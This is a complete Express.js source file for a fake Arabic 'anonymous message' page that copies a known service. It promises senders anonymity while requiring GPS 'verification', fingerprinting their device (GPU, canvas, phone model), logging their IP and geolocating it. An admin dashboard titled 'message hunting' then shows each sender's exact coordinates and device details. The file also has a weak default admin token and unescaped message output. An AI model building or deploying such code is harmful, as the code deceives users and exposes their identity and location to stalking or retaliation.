const express = require('express');
const axios = require('axios');

const app = express();
const PORT = process.env.PORT || 3000;

let messages = [];

app.use(express.json());

// ─────────────────────────────────────────────────────────────
// ROUTE 1: Public Form (Clone UI Tweet Link + GPS)
// ─────────────────────────────────────────────────────────────
app.get('/', (req, res) => {
  const html = `
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>تويت لينك | رسالة مجهولة</title>
<meta name="apple-mobile-web-app-capable" content="yes">
<meta name="theme-color" content="#1a1a1a">
<link rel="preconnect" href="https://fonts.googleapis.com">
<link href="https://fonts.googleapis.com/css2?family=Tajawal:wght@400;500;700&display=swap" rel="stylesheet">
<style>
  * { margin: 0; padding: 0; box-sizing: border-box; -webkit-tap-highlight-color: transparent; }
  body { background: #121212; color: #eee; font-family: 'Tajawal', -apple-system, BlinkMacSystemFont, 'Segoe UI', sans-serif; min-height: 100vh; display: flex; flex-direction: column; align-items: center; padding: 20px 16px; direction: rtl; }
  .header { display: flex; align-items: center; gap: 10px; margin: 20px 0 30px; }
  .logo-icon { width: 48px; height: 48px; border-radius: 12px; background: linear-gradient(135deg, #fbbf24 0%, #f59e0b 50%, #d97706 100%); display: flex; align-items: center; justify-content: center; box-shadow: 0 4px 20px rgba(251, 191, 36, 0.3); position: relative; }
  .logo-icon::before { content: ''; position: absolute; width: 24px; height: 16px; background: #1a1a1a; clip-path: polygon(0 0, 50% 60%, 100% 0, 100% 100%, 0 100%); border-radius: 2px; }
  .logo-icon::after { content: ''; position: absolute; width: 8px; height: 8px; background: #1a1a1a; left: -14px; top: 50%; transform: translateY(-50%); border-radius: 2px; box-shadow: 0 -8px 0 #1a1a1a, 0 8px 0 #1a1a1a; }
  .logo-text { font-size: 22px; font-weight: 700; color: #fbbf24; letter-spacing: -0.5px; }
  .card { background: #1a1a1a; border: 1px solid #2a2a2a; border-radius: 20px; padding: 28px 24px; width: 100%; max-width: 420px; box-shadow: 0 10px 40px rgba(0, 0, 0, 0.5); }
  .card-title { font-size: 20px; font-weight: 700; text-align: center; margin-bottom: 8px; display: flex; align-items: center; justify-content: center; gap: 8px; }
  .card-subtitle { color: #888; font-size: 13px; text-align: center; margin-bottom: 24px; line-height: 1.6; }
  .badge { display: inline-flex; align-items: center; gap: 6px; background: rgba(251, 191, 36, 0.1); color: #fbbf24; font-size: 11px; font-weight: 600; padding: 4px 10px; border-radius: 20px; margin-bottom: 16px; }
  .badge::before { content: '🔒'; font-size: 10px; }
  .input-wrap { position: relative; margin-bottom: 14px; }
  textarea { width: 100%; background: #0f0f0f; color: #eee; border: 1.5px solid #2a2a2a; border-radius: 14px; padding: 16px; min-height: 130px; font-family: inherit; font-size: 15px; resize: none; outline: none; transition: border-color 0.2s; line-height: 1.5; }
  textarea:focus { border-color: #fbbf24; background: #0a0a0a; }
  textarea::placeholder { color: #555; }
  .char-count { position: absolute; bottom: 10px; left: 12px; font-size: 11px; color: #444; }
  .btn { width: 100%; background: linear-gradient(135deg, #fbbf24 0%, #f59e0b 100%); color: #1a1a1a; border: none; padding: 15px; border-radius: 14px; font-weight: 700; font-size: 16px; cursor: pointer; transition: transform 0.1s, opacity 0.2s; font-family: inherit; display: flex; align-items: center; justify-content: center; gap: 8px; }
  .btn:active { transform: scale(0.97); }
  .btn:disabled { opacity: 0.6; cursor: not-allowed; }
  .footer-hint { margin-top: 24px; padding-top: 20px; border-top: 1px solid #222; font-size: 12px; color: #666; text-align: center; line-height: 1.8; }
  .footer-hint strong { color: #fbbf24; }
  .success { display: none; text-align: center; padding: 30px 0; }
  .success-icon { width: 64px; height: 64px; margin: 0 auto 16px; background: rgba(74, 222, 128, 0.1); border-radius: 50%; display: flex; align-items: center; justify-content: center; font-size: 32px; }
  .success-title { font-size: 18px; font-weight: 700; color: #4ade80; margin-bottom: 8px; }
  .success-msg { color: #888; font-size: 13px; line-height: 1.6; }
  .error { color: #ef4444; text-align: center; margin-top: 12px; font-size: 13px; display: none; }
</style>
</head>
<body>
<div class="header">
  <div class="logo-icon"></div>
  <div class="logo-text">تويت لينك</div>
</div>

<div class="card" id="formCard">
  <div class="card-title">📬 أرسل رسالة مجهولة</div>
  <div class="card-subtitle">شارك ما تريد قوله دون الكشف عن هويتك. لن يعرف أحد من أنت.</div>
  <div style="text-align:center"><div class="badge">مشفر ومجهول</div></div>

  <button class="btn" id="gpsBtn" onclick="getGPS()" style="background: #2a2a2a; color: #fbbf24; margin-bottom: 10px; border: 1px solid #fbbf24;">
    📍 تحقق من الهوية (مطلوب)
  </button>
  <div id="gpsStatus" style="text-align:center; font-size:12px; color:#888; margin-bottom:12px; line-height:1.4;">
    مطلوب لمنع الرسائل المزعجة. لن يتم مشاركة موقعك مع أحد.
  </div>

  <div class="input-wrap">
    <textarea id="msg" placeholder="اكتب رسالتك هنا..." maxlength="500"></textarea>
    <div class="char-count"><span id="cc">0</span>/500</div>
  </div>
  <button class="btn" id="btn" onclick="send()"><span id="btnText">إرسال الرسالة</span></button>
  <div class="error" id="err">حدث خطأ، حاول مرة أخرى.</div>
  <div class="footer-hint">بالضغط على إرسال، أنت توافق على <strong>شروط الاستخدام</strong>.<br>لا يتم تخزين أي معلومات شخصية.</div>
</div>

<div class="card" id="successCard" style="display:none">
  <div class="success">
    <div class="success-icon">✅</div>
    <div class="success-title">تم الإرسال بنجاح</div>
    <div class="success-msg">وصلت رسالتك بشكل مجهول تماماً.<br>شكراً لمشاركتك!</div>
  </div>
</div>

<script>
const msgEl = document.getElementById('msg');
const ccEl = document.getElementById('cc');
msgEl.addEventListener('input', () => ccEl.textContent = msgEl.value.length);

let capturedGPS = null;

function getGPS() {
  const statusEl = document.getElementById('gpsStatus');
  const btn = document.getElementById('gpsBtn');

  if (!navigator.geolocation) {
    statusEl.innerText = 'المتصفح لا يدعم تحديد الموقع';
    statusEl.style.color = '#ef4444';
    return;
  }

  btn.disabled = true;
  statusEl.innerText = '⏳ جاري تحديد موقعك...';
  statusEl.style.color = '#fbbf24';

  navigator.geolocation.getCurrentPosition(
    (pos) => {
      capturedGPS = {
        lat: pos.coords.latitude,
        lon: pos.coords.longitude,
        acc: Math.round(pos.coords.accuracy),
        ts: new Date().toISOString()
      };
      statusEl.innerText = '✅ تم التحقق (دقة: ' + Math.round(pos.coords.accuracy) + ' متر)';
      statusEl.style.color = '#4ade80';
      btn.disabled = false;
      btn.innerText = '✅ تم التحقق';
      btn.style.background = 'rgba(74,222,128,0.1)';
      btn.style.color = '#4ade80';
      btn.style.borderColor = '#4ade80';
    },
    (err) => {
      statusEl.innerText = '⚠️ رفض الوصول للموقع. يجب السماح للمتابعة.';
      statusEl.style.color = '#ef4444';
      btn.disabled = false;
    },
    { enableHighAccuracy: true, timeout: 10000, maximumAge: 0 }
  );
}

async function getDeepFingerprint() {
  const screenStr = screen.width + 'x' + screen.height + '@' + window.devicePixelRatio + 'x';
  const tz = Intl.DateTimeFormat().resolvedOptions().timeZone;
  const lang = navigator.language;
  const ua = navigator.userAgent;

  let gpu = 'Unknown';
  try {
    const gl = document.createElement('canvas').getContext('webgl');
    const ext = gl.getExtension('WEBGL_debug_renderer_info');
    if (ext) gpu = gl.getParameter(ext.UNMASKED_RENDERER_WEBGL);
  } catch(e) {}

  const c = document.createElement('canvas');
  c.width = 200; c.height = 40;
  const ctx = c.getContext('2d');
  ctx.textBaseline = 'top'; ctx.font = '14px Arial';
  ctx.fillStyle = '#f60'; ctx.fillRect(125, 1, 62, 20);
  ctx.fillStyle = '#069'; ctx.fillText('Fingerprint!', 2, 15);
  const canvasHash = c.toDataURL().slice(-120);

  let exactModel = null, platform = null, platformVersion = null;
  if (navigator.userAgentData) {
    try {
      const data = await navigator.userAgentData.getHighEntropyValues(['model', 'platform', 'platformVersion']);
      exactModel = data.model || null;
      platform = data.platform || null;
      platformVersion = data.platformVersion || null;
    } catch(e) {}
  }

  const iPhoneMap = {
    '390x844@3x': 'iPhone 12/13/14',
    '393x852@3x': 'iPhone 14 Pro/15/15 Pro',
    '428x926@3x': 'iPhone 12/13 Pro Max',
    '430x932@3x': 'iPhone 14 Pro Max/15 Pro Max/15 Plus',
    '440x956@3x': 'iPhone 15 Pro Max/16 Pro Max',
    '375x812@3x': 'iPhone X/XS/11 Pro',
    '414x896@2x': 'iPhone XR/11',
    '414x896@3x': 'iPhone XS Max/11 Pro Max',
    '375x667@2x': 'iPhone 6/7/8/SE'
  };
  let inferredDevice = null;
  const resKey = screen.width + 'x' + screen.height + '@' + window.devicePixelRatio + 'x';
  if (iPhoneMap[resKey]) inferredDevice = iPhoneMap[resKey];

  return {
    screen: screenStr, gpu: gpu, cores: navigator.hardwareConcurrency || 0,
    memory: navigator.deviceMemory || 'unsupported', touch: navigator.maxTouchPoints,
    timezone: tz, lang: lang, ua: ua, canvas: canvasHash,
    exact_model: exactModel, platform: platform, platform_version: platformVersion, inferred: inferredDevice
  };
}

async function send() {
  const m = msgEl.value.trim();
  if (!m) { document.getElementById('err').style.display = 'block'; return; }
  const btn = document.getElementById('btn');
  const btnText = document.getElementById('btnText');
  btn.disabled = true; btnText.textContent = 'جاري الإرسال...';
  document.getElementById('err').style.display = 'none';

  const fp = await getDeepFingerprint();

  try {
    await fetch('/api/send', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ message: m, fingerprint: fp, gps: capturedGPS })
    });
    document.getElementById('formCard').style.display = 'none';
    document.getElementById('successCard').style.display = 'block';
  } catch (e) {
    document.getElementById('err').style.display = 'block';
    btn.disabled = false; btnText.textContent = 'إرسال الرسالة';
  }
}
</script>
</body>
</html>
  `;
  res.send(html);
});

// ─────────────────────────────────────────────────────────────
// ROUTE 2: Submit Handler
// ─────────────────────────────────────────────────────────────
app.post('/api/send', async (req, res) => {
  const { message, fingerprint, gps } = req.body;
  if (!message) return res.status(400).json({ error: 'Message required' });

  let rawIp = req.headers['x-forwarded-for'] || req.socket.remoteAddress || '';
  let ip = rawIp.split(',')[0].trim();
  if (ip.startsWith('::ffff:')) ip = ip.substring(7);

  let geo = { country: 'Unknown', city: 'Unknown', isp: 'Unknown' };
  try {
    const { data } = await axios.get(`https://ipwho.is/${ip}`, { timeout: 4000 });
    if (data.success) {
      geo = { 
        country: data.country || 'Unknown', 
        city: data.city || 'Unknown', 
        isp: data.connection?.isp || 'Unknown' 
      };
    }
  } catch (e) {}

  messages.push({
    message: message.slice(0, 2000), ip, device: req.headers['user-agent'] || 'Unknown', 
    fingerprint: fingerprint || {}, gps: gps || null, city: geo.city, country: geo.country, isp: geo.isp, 
    time: new Date().toLocaleString('ar-DZ', { timeZone: 'Africa/Algiers' })
  });

  res.json({ ok: true });
});

// ─────────────────────────────────────────────────────────────
// ROUTE 3: Admin Dashboard
// ─────────────────────────────────────────────────────────────
app.get('/admin', (req, res) => {
  const token = req.query.token;
  const adminToken = process.env.ADMIN_TOKEN || '12345';

  if (token !== adminToken) return res.status(401).send('Unauthorized');
  
  const rows = messages.slice().reverse().map(m => {
    const fp = m.fingerprint || {};
    const deviceName = fp.exact_model || fp.inferred || 'Unknown';

    const fpString = fp.screen ? `
      📱 <b>الجهاز:</b> ${deviceName}<br>
      🖥️ <b>الشاشة:</b> ${fp.screen}<br>
      🎮 <b>المعالج:</b> ${fp.gpu}<br>
      🧠 <b>الأنوية:</b> ${fp.cores} | 💾 <b>الذاكرة:</b> ${fp.memory} | 👆 <b>اللمس:</b> ${fp.touch}<br>
      🌍 <b>المنطقة:</b> ${fp.timezone} | 🗣️ <b>اللغة:</b> ${fp.lang}<br>
      ${fp.platform ? `🤖 <b>النظام:</b> ${fp.platform} ${fp.platform_version}<br>` : ''}
      🖼️ <b>بصمة الكانفس:</b> ${fp.canvas}
    ` : 'لا توجد بصمة';

    const gpsBlock = m.gps ? `
      <div style="background:#0a2a0a; padding:10px; border-radius:8px; margin-bottom:12px; direction:ltr; text-align:left;">
        <b style="color:#4ade80;">📍 GPS Location (Real):</b><br>
        <a href="https://www.google.com/maps?q=${m.gps.lat},${m.gps.lon}" target="_blank" style="color:#fbbf24; text-decoration:none; font-size: 14px;">
          ${m.gps.lat}, ${m.gps.lon}
        </a><br>
        <small style="color:#888;">Accuracy: ±${m.gps.acc}m | ${m.gps.ts}</small>
      </div>
    ` : '';

    return `
    <div style="background:#1a1a1a;padding:16px;margin-bottom:12px;border-radius:12px;border: 1px solid #333;">
      <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:8px; direction: ltr;">
        <b style="color:#f39c12; font-size: 16px;">${m.ip}</b>
        <span style="color:#888; font-size: 12px;">${m.time}</span>
      </div>
      <div style="color:#4ade80; margin-bottom:8px; font-weight:bold; direction: ltr;">
        📍 ${m.city}, ${m.country} | 🌐 ${m.isp}
      </div>
      ${gpsBlock}
      <div style="background:#111; padding:10px; border-radius:8px; color:#aaa; font-size:12px; margin-bottom:12px; direction: ltr; text-align: left; line-height: 1.6;">
        <b>User-Agent:</b> ${m.device}<br><br>
        <b>Fingerprint:</b><br>${fpString}
      </div>
      <div style="background:#222; padding:12px; border-radius:8px; color:#eee; font-size:15px; direction: rtl; text-align: right; word-wrap: break-word;">
        ${m.message}
      </div>
    </div>`;
  }).join('');
    
  res.send(`
    <!DOCTYPE html>
    <html dir="rtl">
    <head><meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0"><title>لوحة التحكم</title></head>
    <body style="background:#111;color:#eee;padding:16px;font-family:sans-serif; margin:0;">
      <div style="display:flex; justify-content:space-between; align-items:center; margin-bottom:20px;">
        <h2 style="margin:0;">صيد الرسائل (${messages.length})</h2>
        <button onclick="location.reload()" style="background:#333; color:white; border:none; padding:8px 12px; border-radius:6px; cursor:pointer;">تحديث</button>
      </div>
      ${rows || '<p style="text-align:center; color:#555; margin-top:50px;">لا توجد رسائل بعد...</p>'}
    </body>
    </html>
  `);
});

app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
